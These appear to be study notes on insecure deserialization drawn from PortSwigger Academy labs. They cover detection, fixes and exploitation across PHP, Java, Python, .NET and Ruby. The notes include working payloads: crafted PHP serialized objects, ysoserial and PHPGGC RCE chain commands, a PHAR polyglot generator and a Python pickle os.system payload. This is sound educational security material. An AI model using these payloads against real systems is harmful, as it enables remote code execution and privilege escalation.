# Insecure deserialization

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *Insecure deserialization*

Placeholders: `TARGET` is the vulnerable site and `COLLABORATOR` is your Burp Collaborator domain.

## Description

**Serializing** converts an object into text or bytes to store or send it. **Deserializing** rebuilds it. If the data comes from the user, the attacker can change its attributes or even create objects of **another class** available in the application.

The attack often happens **during** deserialization, so checking the object afterwards is too late.

| Term | Meaning |
| --- | --- |
| Magic method | Runs by itself at some event: `__wakeup()`, `__destruct()` in PHP, `readObject()` in Java |
| Gadget | Existing code in the application that the attacker reuses |
| Gadget chain | Several gadgets connected, from a magic method (kick-off) to a dangerous function (sink) |

The vulnerability is deserializing user data, not the existence of gadgets. Removing a known chain does not fix it.

**Impact:** from changing a role to remote code execution.

## How to detect it

**Recognise the format** in cookies, parameters, headers and files (decode URL and Base64 first):

| Language | Raw signs | In Base64 |
| --- | --- | --- |
| PHP | `O:4:"User":2:{s:4:"name";...}` | `Tzo0...`, `YTo...` |
| Java | bytes `ac ed 00 05` | `rO0AB...` |
| Ruby (Marshal) | bytes `04 08` | `BAh...` |
| Python (pickle) | byte `80` and version | `gASV...` (protocol 4) |
| .NET (BinaryFormatter) | bytes `00 01 00 00 00 ff ff ff ff` | `AAEAAAD/////` |

The Ruby, Python and .NET rows do not come from the Academy.

**In source code** look for: `unserialize()`, `readObject()`, `Marshal.load`, `pickle.loads`, `BinaryFormatter`.

**Test it:**

1. Change one byte. A deserialization error confirms that it is processed, and often reveals the library and version.
2. Java: use the `URLDNS` chain with Collaborator. It only needs classes from the JDK, so it does not depend on the libraries installed.
3. If there is no DNS: `JRMPClient` with a local IP and another filtered one. A difference in time confirms it.

**PHP format:** `O:4:"User"` is an object with a 4-letter class name, `s:3:"bob"` a 3-character string, `i:0` an integer, `b:1` true, `a:2` an array. Update the lengths if you change text.

## How to fix or prevent it

1. **Do not deserialize user data.** Use a plain data format such as JSON.
2. If it is unavoidable, sign the data (HMAC) and verify the signature **before** deserializing. Protect the key.
3. Write your own method for each class, with only the necessary fields.
4. Do not rely on removing gadgets.

PHP (`allowed_classes`) and Java (`ObjectInputFilter`) can also limit the accepted classes. It reduces the risk but does not replace the above.

Vulnerable:

```php
$user = unserialize(base64_decode($_COOKIE['session']));
```

Fixed:

```php
[$data, $sig] = array_pad(explode('.', $_COOKIE['session'] ?? '', 2), 2, '');
if (!hash_equals(hash_hmac('sha256', $data, $key), $sig)) { http_response_code(403); exit; }
$user = json_decode(base64_decode($data), true, 8, JSON_THROW_ON_ERROR);
```

Java, with a class filter:

```java
ObjectInputStream in = new ObjectInputStream(stream);
in.setObjectInputFilter(ObjectInputFilter.Config.createFilter("com.example.Token;maxdepth=5;!*"));
```

Add to the list only the exact classes that `Token` needs. Allowing all of `java.base` leaves chains such as `URLDNS` available.

## Techniques and payloads

Burp's **Inspector** decodes and re-encodes the cookie for you. For binary formats, use the Hackvertor extension, which updates the lengths.

### 1. Change an attribute

**When:** the object contains a role or privilege.

```text
O:4:"User":2:{s:8:"username";s:5:"alice";s:5:"admin";b:1;}
```

Lab: Modifying serialized objects (Apprentice)

### 2. Change the data type

**When:** PHP 7 or earlier compares with `==`. The integer `0` is equal to any text that does not start with a number.

```text
O:4:"User":2:{s:8:"username";s:13:"administrator";s:7:"api_key";i:0;}
```

It does not work in PHP 8.

Lab: Modifying serialized data types (Practitioner)

### 3. Take advantage of an existing function

**When:** the application uses an attribute in a dangerous operation, such as deleting the file in `photo_path` when you delete your account.

```text
s:10:"photo_path";s:13:"/tmp/test.txt"
```

The length must match the text exactly.

Lab: Using application functionality to exploit insecure deserialization (Practitioner)

### 4. Inject an object of another class

**When:** you can read source code and there is a class with a dangerous magic method.

**Identify:** try backup copies, such as `/libs/ReportCache.php~`. Look for `__wakeup`, `__destruct` and `__toString`.

```text
O:11:"ReportCache":1:{s:8:"tmp_path";s:13:"/tmp/test.txt";}
```

Lab: Arbitrary object injection in PHP (Practitioner)

### 5. Ready-made chains

**When:** you do not have the code, but know or guess the library.

**Java, with ysoserial.** Detection first:

```bash
java -jar ysoserial-all.jar URLDNS 'http://COLLABORATOR' | base64 -w0
```

Execution, on Java 16 or later:

```bash
java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED \
     --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED \
     --add-opens=java.base/java.net=ALL-UNNAMED \
     --add-opens=java.base/java.util=ALL-UNNAMED \
     -jar ysoserial-all.jar CommonsCollections4 'nslookup COLLABORATOR' | base64 -w0
```

URL-encode the result in the cookie. If a chain fails, try the others: it depends on the library version.

**PHP, with PHPGGC:**

```bash
./phpggc -l symfony
./phpggc Symfony/RCE4 exec 'nslookup COLLABORATOR' | base64 -w0
```

**Signed cookie:** you need the key. Look for it in `phpinfo.php`, debug pages and backups, and sign the new object:

```php
<?php
$object = "BASE64-OBJECT";
$key = "LEAKED-KEY";
echo urlencode('{"token":"'.$object.'","sig_hmac_sha1":"'.hash_hmac('sha1', $object, $key).'"}');
```

**Ruby:** there is no tool as established. Search for documented chains, such as "Universal Deserialisation Gadget for Ruby 2.x-3.x", and change the command.

Labs:

- Exploiting Java deserialization with Apache Commons (Practitioner)
- Exploiting PHP deserialization with a pre-built gadget chain (Practitioner)
- Exploiting Ruby deserialization using a documented gadget chain (Practitioner)

### 6. Build your own chain

**When:** you have the source code and no known chain works.

**Method:**

1. List the classes with magic methods that run by themselves.
2. Follow what they do with their attributes.
3. Stop when you reach a dangerous function: `exec`, `call_user_func`, `unlink`, an SQL query, a template.
4. Create the object with the attributes that follow that path.

**PHP example.** `ReportCache::__wakeup()` reads a property of `rows`. If `rows` is a `LazyList`, the property does not exist, so `__get()` runs `call_user_func(callback, name)`:

```text
O:11:"ReportCache":2:{s:6:"format";s:2:"id";s:4:"rows";O:8:"LazyList":1:{s:8:"callback";s:4:"exec";}}
```

**Java example.** A class whose `readObject()` puts an attribute into an SQL query turns deserialization into SQL injection. Write a small program with the same package, class name and `serialVersionUID`, or use Hackvertor to change the text quickly:

```java
ByteArrayOutputStream b = new ByteArrayOutputStream();
new ObjectOutputStream(b).writeObject(new ReportFilter("'"));
System.out.println(Base64.getEncoder().encodeToString(b.toByteArray()));
```

A chain does not need to end in command execution. SQL injection, SSRF or template injection are also valid ends.

Labs:

- Developing a custom gadget chain for PHP deserialization (Expert)
- Developing a custom gadget chain for Java deserialization (Expert)

### 7. PHAR: deserialization without `unserialize()`

**When:** PHP 7 or earlier, you can upload a file, and you control a path used by a file function, even a harmless one such as `file_exists()`.

A PHAR file stores serialized metadata, and PHP deserializes it when it opens `phar://`. The extension does not matter, so it can be disguised as a JPG (polyglot).

```text
GET /image.php?file=phar://uploads/USERNAME
```

Basic generator:

```php
<?php
class ReportCache {}
$o = new ReportCache;
$o->tmp_path = 'x';
$p = new Phar('p.phar');
$p->startBuffering();
$p->setStub("\xFF\xD8\xFF\xE0 <?php __HALT_COMPILER(); ?>");
$p->addFromString('a.txt', 'a');
$p->setMetadata($o);
$p->stopBuffering();
```

```bash
php -d phar.readonly=0 gen.php && mv p.phar p.jpg
```

If the server checks the image completely, you need a real JPG polyglot. PHPGGC creates it with `-pj image.jpg`.

Lab: Using PHAR deserialization to deploy a custom gadget chain (Expert)

## Beyond the Academy

Additions that do not come from the Academy.

### PHP 8 and PHAR

From PHP 8.0, metadata is no longer deserialized automatically when opening `phar://`. It happens only when calling `getMetadata()`. Check the version before spending time on it.

### Python

```python
import pickle, base64, os
class P:
    def __reduce__(self):
        return (os.system, ('nslookup COLLABORATOR',))
print(base64.b64encode(pickle.dumps(P())).decode())
```

Unsafe YAML has the same effect (`yaml.load` with an unsafe loader). Machine learning models in `.pkl` or `.pt` format are also a vector.

### .NET

- `ysoserial.net` generates chains for `BinaryFormatter`, `LosFormatter`, `Json.NET` and others. .NET 9 removed the implementation of `BinaryFormatter`.
- **ViewState** (`__VIEWSTATE`) is serialized data. It is exploitable if its signature (MAC) is not validated, which only happens in old versions, or if you know the `machineKey`.
- In Json.NET, look for `$type` in the JSON: it indicates `TypeNameHandling` is active.

### Java beyond cookies

- JSON with types: Jackson (`enableDefaultTyping`, `@class`) and Fastjson (`@type`).
- XStream, SnakeYAML, Hessian and Kryo.
- RMI, JMX and T3 ports.
- Apache Shiro: `rememberMe` cookie encrypted with a known default key.
- The GadgetProbe extension finds out which classes exist on the server, using DNS.

### Node.js

`node-serialize` runs functions marked with `_$$ND_FUNC$$_`.

### Testing safely

- Start with DNS (`URLDNS`) or a delay, not with commands that change files.
- A chain with the wrong version may cause errors in the service. In production, ask before testing several in a row.
- An error when changing the object proves that it is processed, not that it is exploitable. Show the interaction with Collaborator.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why is checking the type after deserialization too late?</summary>

Methods such as `readObject()` or `__wakeup()` run while the object is being rebuilt. The chain has finished before the application receives the result. The check must come first: a signature on the data, or a filter that rejects classes before they are created.

</details>

<details>
<summary>Why is <code>URLDNS</code> a good first test in Java?</summary>

It uses only classes from the JDK, so it does not depend on libraries, and its only effect is a DNS lookup. An interaction proves that the object was deserialized. It does not prove that code execution is possible, which needs a suitable chain.

</details>

<details>
<summary>Does removing the vulnerable library fix the problem?</summary>

No. It removes one known chain. Another dependency may provide a new one, now or after an update. The vulnerability is the deserialization of untrusted data, not the gadget.

</details>

<details>
<summary>Is replacing native serialization with JSON always enough?</summary>

Only if the JSON contains plain data. Libraries that read a class name from the document, such as Json.NET with `TypeNameHandling` or Jackson with polymorphic typing, can create objects chosen by the attacker. The expected type must be fixed in the code.

</details>

## References

- [Top 10 web hacking techniques of 2018 (#6, PHAR deserialization)](https://portswigger.net/research/top-10-web-hacking-techniques-of-2018)
